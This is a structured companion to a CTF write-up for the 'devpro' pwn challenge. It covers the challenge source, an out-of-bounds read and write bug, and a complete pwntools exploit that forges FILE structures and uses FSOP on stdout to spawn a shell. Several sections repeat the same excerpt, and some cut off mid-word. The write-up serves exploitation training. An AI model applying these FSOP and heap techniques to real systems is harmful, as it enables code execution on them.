# devpro

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-1E2A69CC91B08C27`
> Repository: nobodyisnobody/write-ups
> Original path: Blackhat.MEA.CTF.Finals.2023/pwn/devpro/README.md
> Source: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/Blackhat.MEA.CTF.Finals.2023/pwn/devpro/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `mitigations`
**Platform:** Blackhat.MEA.CTF.Finals.2023
**Difficulty:** 

## Description

The source code was provided, so no reversing effort was needed. Here is the source code: the challenge display these options to the player: let's go through each option quickly: 1 - Open device, allows you to open one of these three devices: /dev/urandom, /dev/null and /dev/zero in "rb+" mode which is basically read/write mode, device FILE descriptor is stored in global var g_dev. /dev/urandom: Provides an interface to a secure pseudo-random number generator. /dev/null: Represents a null device, discarding all data written to it. /dev/zero: Yields an infinite stream of null bytes when read; writing to it discards the data. 2 - Allocate buffer, allows you to allocate with malloc one buffer up to 0x400 bytes, its address is stored in the g_bufglobal var, and its size is stored in g_size global var 3 - Read device, allows you to read g_size bytes from g_devdevice into allocated buffer poin

## Concept

The source code was provided, so no reversing effort was needed. Here is the source code: the challenge display these options to the player: let's go through each option quickly: 1 - Open device, allows you to open one of these three devices: /dev/urandom, /dev/null and /dev/zero in "rb+" mode which is basically read/write mode, device FILE descriptor is stored in global var g_dev. /dev/urandom: Provides an interface to a secure pseudo-random number generator. /dev/null: Represents a null device, discarding all data written to it. /dev/zero: Yields an infinite stream of null bytes when read; writing to it discards the data. 2 - Allocate buffer, allows you to allocate with malloc one buffer up to 0x400 bytes, its address is stored in the g_bufglobal var, and its size is stored in g_size global var 3 - Read device, allows you to read g_size bytes from g_devdevice into allocated buffer poin

## Objective

Reproduce the documented solution for devpro and recover the flag.

## Prerequisites

- The source code was provided, so no reversing effort was needed. Here is the source code: the challenge display these options to the player: let's go through each option quickly: 1 - Open device, allows you to open one of these three devices: /dev/urandom, /dev/null and /dev/zero in "rb+" mode which is basically read/write mode, device FILE descriptor is stored in global var g_dev. /dev/urandom: P

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 1 - The challenge setup
- 1 - The challenge setup (command 2)
- 2 - The vulnerabilities
- 3 - So.. what's the plan ?

## Tools

python, pwntools, gdb, file

## Phases

### analysis: 1 - The challenge setup

The source code was provided, so no reversing effort was needed. Here is the source code: the challenge display these options to the player: let's go through each option quickly: 1 - Open device, allows you to open one of these three devices: /dev/urandom, /dev/null and /dev/zero in "rb+" mode which is basically read/write mode, device FILE descriptor is stored in global var g_dev. /dev/urandom: Provides an interface to a secure pseudo-random number generator. /dev/null: Represents a null device

```c
#include 
#include 
#include 
#include 
#include 

size_t g_size = 0;
unsigned char *g_buf = NULL;
FILE *g_dev = NULL;

int getint(const char *msg) {
  int val;
  printf("%s", msg);
  if (scanf("%d%*c", &val) != 1)
    exit(1);
  return val;
}

void open_device() {
  if (g_dev) {
    puts("[-] Device already open");
    return;
  }

  puts("Which device to open?\n"
       "1. /dev/urandom\n"
       "2. /dev/null\n"
       "3. /dev/zero");
  switch (getint("> ")) {
    case 1: g_dev = fopen("/dev/urandom", "rb+"); break;
    case 2: g_dev = fopen("/dev/null", "rb+"); break;
    case 3: g_dev = fopen("/dev/zero", "rb+"); break;
    default: puts("[-] Invalid choice"); return;
  }

  setvbuf(g_dev, NULL, _IONBF, 0);
  puts("[+] OK");
}

void close_device() {
  if (!g_dev) {
    puts("[-] No device opened");
    return;
  }

  fclose(g_dev);
  g_dev = NULL;
  puts("[+] OK");
}

void read_device() {
  if (!g_dev) {
    puts("[-] No device opened");
    return;
  } else if (!g_buf) {
    puts("[-] No buffer allocated");
    return;
  }

  fread(g_buf, 1, g_size, g_dev);
  for (size_t i = 0; i  0x400) {
    puts("[-] Size too big");
    return;
  }

  if (g_buf)
    free(g_buf);
  g_buf = (unsigned char*)malloc(g_size);
  memset(g_buf, 0, g_size);
}

int main() {
  puts("1. Open device\n"
       "2. Allocate buffer\n"
       "3. Read device\n"
       "4. Write device\n"
       "5. Close device");
  while (1) {
    switch (getint("> ")) {
      case 1: open_device(); break;
      case 2: alloc_buffer(); break;
      case 3: read_device(); break;
      case 4: write_device(); break;
      case 5: close_device(); break;
      default:
        return 0;
    }
  }
}

__attribute__((constructor))
void setup(void) {
  setvbuf(stdin, NULL, _IONBF, 0);
  setvbuf(stdout, NULL, _IONBF, 0);
  setvbuf(stderr, NULL, _IONBF, 0);
}
```

### analysis: 1 - The challenge setup (command 2)

The source code was provided, so no reversing effort was needed. Here is the source code: the challenge display these options to the player: let's go through each option quickly: 1 - Open device, allows you to open one of these three devices: /dev/urandom, /dev/null and /dev/zero in "rb+" mode which is basically read/write mode, device FILE descriptor is stored in global var g_dev. /dev/urandom: Provides an interface to a secure pseudo-random number generator. /dev/null: Represents a null device

```bash
1. Open device
2. Allocate buffer
3. Read device
4. Write device
5. Close device
```

### analysis: 2 - The vulnerabilities

The main vulnerability is in alloc_buffer()function: if the requested size is bigger than 0x400, the buffer will not be freed and re-allocated, but the g_size global var will still be updated to the user requested size, and function will return. So after this, when we will use read_device() and write_device() functions, the updated size will be used on an buffer of a smaller size, that will lead to an oob read or write. The read & write functions does not check if the size is correct, and believ

```c
void alloc_buffer() {
  g_size = getint("Size: ");		// update g_size to the user requested size
  if (g_size > 0x400) {
    puts("[-] Size too big");
    return;
  }

  if (g_buf)
    free(g_buf);
  g_buf = (unsigned char*)malloc(g_size);
  memset(g_buf, 0, g_size);
}
```

**Expected:** return.

### analysis: 3 - So.. what's the plan ?

Ok, we have a oob read and write, but we can only read zeroes or random data or nothing, as /dev/null actually returns nothing.. So what we can do now? let's check first program protections:

```bash
Arch:     amd64-64-little
    RELRO:    Full RELRO
    Stack:    Canary found
    NX:       NX enabled
    PIE:      PIE enabled
    SHSTK:    Enabled
    IBT:      Enabled
```

**Expected:** returns nothing.

### exploitation: 2 - bypass our limitations

the read_device() function actually read data from the device, so with our oob vuln we could write over the FILEstructure just after our 0x400 chunk, but we can only write zeroes or random data.. so what can we do with that? let's check the heap state in this picture you can see the 0x400 chunk that starts at 0x56490441e2a0 (part filled with only zeroes are not displayed) then at 0x56490441e6b0 start the FILE structure from our device opened. we can check FILE structure content in gef too: looki

```python
write( p64(0)*3+p64(libc.sym['_IO_2_1_stderr_'])+p8(0) )  # last p8(0) is _fileno
```

### analysis: 3 - abusing of FILE structure

Ok, now, we can forge totally the FILE structure, and we are gonna change it to a controlled write primitive. let's look at this part of the exploit: We are now modifying the FILE structure to make its write buffers point to libc stdout (_IO_2_1_stdout_) like this we will be able to use FSOP on stdout to get code execution. If you don"t know what is FSOP have a look to my previous write-up: https://github.com/nobodyisnobody/docs/tree/main/code.execution.on.last.libc#3---the-fsop-way-targetting-s

```python
# this payload will change the buffer addresses in file structure to use it as a write primitive
# we will write over stdout in libc like this
payload = b'\x00'*0x408+p64(0x1e1)+p64(0x5fbad2483)+p64(0)*4+p64(libc.sym['_IO_2_1_stdout_'])+p64(libc.sym['_IO_2_1_stdout_']+232)*2+p64(libc.sym['_IO_2_1_stdout_']+233)
print('len = '+str(len(payload)))
# failed alloc to modify size to the size of our payload
alloc(len(payload))
# write payload (yes a read is a write in this case)
read()
p.send(payload)
```

### analysis: 3 - abusing of FILE structure (command 2)

Ok, now, we can forge totally the FILE structure, and we are gonna change it to a controlled write primitive. let's look at this part of the exploit: We are now modifying the FILE structure to make its write buffers point to libc stdout (_IO_2_1_stdout_) like this we will be able to use FSOP on stdout to get code execution. If you don"t know what is FSOP have a look to my previous write-up: https://github.com/nobodyisnobody/docs/tree/main/code.execution.on.last.libc#3---the-fsop-way-targetting-s

```python
# some constants
stdout_lock = libc.address + 0x21ba70   # _IO_stdfile_1_lock  (symbol not exported)
stdout = libc.sym['_IO_2_1_stdout_']
fake_vtable = libc.sym['_IO_wfile_jumps']-0x18
# our gadget
gadget = libc.address + 0x0000000000163830  # add rdi, 0x10 ; jmp rcx

fake = FileStructure(0)
fake.flags = 0x3b01010101010101
fake._IO_read_end=libc.sym['system']            # the function that we will call: system()
fake._IO_save_base = gadget
fake._IO_write_end=u64(b'/bin/sh\x00')  # will be at rdi+0x10
fake._lock=stdout_lock
fake._codecvt= stdout + 0xb8
fake._wide_data = stdout+0x200          # _wide_data just need to points to empty zone
fake.unknown2=p64(0)*2+p64(stdout+0x20)+p64(0)*3+p64(fake_vtable)

# write our fake stdout over the real one
write( bytes(fake))
```

### exploitation: 4 - The final exploit

here is the final exploit commented nobodyisnobody, still hacking things...*

```python
#!/usr/bin/env python
# -*- coding: utf-8 -*-
from pwn import *
context.update(arch="amd64", os="linux")
context.log_level = 'info'

exe = ELF("devpro_patched")
libc = ELF("./libc.so.6")

# shortcuts
def logbase(): log.info("libc base = %#x" % libc.address)
def logleak(name, val):  log.info(name+" = %#x" % val)
def sa(delim,data): return p.sendafter(delim,data)
def sla(delim,line): return p.sendlineafter(delim,line)
def sl(line): return p.sendline(line)
def rcu(d1, d2=0):
  p.recvuntil(d1, drop=True)
  # return data between d1 and d2
  if (d2):
    return p.recvuntil(d2,drop=True)

host ,port = 'blackhat.flagyard.com','31704'
if args.REMOTE:
  p = remote(host,port)
else:
  p = process([exe.path])

def open(idx):
  sla('> ', '1')
  sla('> ', str(idx))

def close():
  sla('> ', '5')

def alloc(size):
  sla('> ', '2')
  sla('Size: ', str(size))

def read():
  sla('> ', '3')

def write(data):
  sla('> ', '4')
  sla('Data: ', enhex(data)+'-')

def leakpos(pos):
  for i in range(pos):
    p.recv(3)
  leak = 0
  for i in range(8):
    leak += (u8(unhex(p.recv(2))))<<(i*8)
    p.recv(1)
  return leak

# first we alloc a 0x400 chunk
alloc(0x400)
# open null device
open(2)
# alloc 0x500 chunk (will fails,but will modifiy size)
alloc(0x500)
# oob read of file structure after our 0x400 chunk (will leak libc addresses)
read()
# got our leak & calculate libc base
leak = leakpos(1144)
logleak('leak',leak)
libc.address = leak-0x21a6a0
logbase()

# close device
close()
# open zero device (this one spits zeroes)
open(3)
# try to alloc 0x439 bytes (will fails,but will modifiy size), 
# overwrite with zeroes beginning of file structure
# that will zero the lsb of buffer base where data is stored when writing, 
# and will permit you to write data inside the file structure
alloc(0x439)
read()
# modify the file structure to overwrite the filedescriptor entry to zero
# now it will read input from stdin, instead of an useless device
write( p64(0)*3+p64(libc.sym['_IO_2_1_stderr_'])+p8(0) )

# this payload will change the buffer addresses in file structure to use it as a write primitive
# we will write over stdout in libc like this
payload = b'\x00'*0x408+p64(0x1e1)+p64(0x5fbad2483)+p64(0)*4+p64(libc.sym['_IO_2_1_stdout_'])+p64(libc.sym['_IO_2_1_stdout_']+232)*2+p64(libc.sym['_IO_2_1_stdout_']+233)
print('len = '+str(len(payload)))
# failed alloc to modify size to the size of our payload
alloc(len(payload))
# write payload (yes a read is a write in this case)
read()
p.send(payload)

# from this point what we write will be written in stdout
# so we will prepare a FSOP payload
# https://github.com/nobodyisnobody/docs/tree/main/code.execution.on.last.libc#3---the-fsop-way-targetting-stdout

# some constants
stdout_lock = libc.address + 0x21ba70   # _IO_stdfile_1_lock  (symbol not exported)
stdout = libc.sym['_IO_2_1_stdout_']
fake_vtable = libc.sym['_IO_wfile_jumps']-0x18
# our gadget
gadget = libc.address + 0x0000000000163830  # add rdi, 0x10 ; jmp rcx

fake = FileStructure(0)
fake.flags = 0x3b01010101010101
fake._IO_read_end=libc.sym['system']            # the function that we will call: system()
fake._IO_save_base = gadget
fake._IO_write_end=u64(b'/bin/sh\x00')  # will be at rdi+0x10
fake._lock=stdout_lock
fake._codecvt= stdout + 0xb8
fake._wide_data = stdout+0x200          # _wide_data just need to points to empty zone
fake.unknown2=p64(0)*2+p64(stdout+0x20)+p64(0)*3+p64(fake_vtable)

# write our fake stdout over the real one
write( bytes(fake))

# enjoy shell
p.interactive()
```

## Source

- Repository: `nobodyisnobody/write-ups`
- Path: `Blackhat.MEA.CTF.Finals.2023/pwn/devpro/README.md`
- Commit: `b9cec85168dd73a9e9329b44420024c64f48b8c1`
- URL: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/Blackhat.MEA.CTF.Finals.2023/pwn/devpro/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
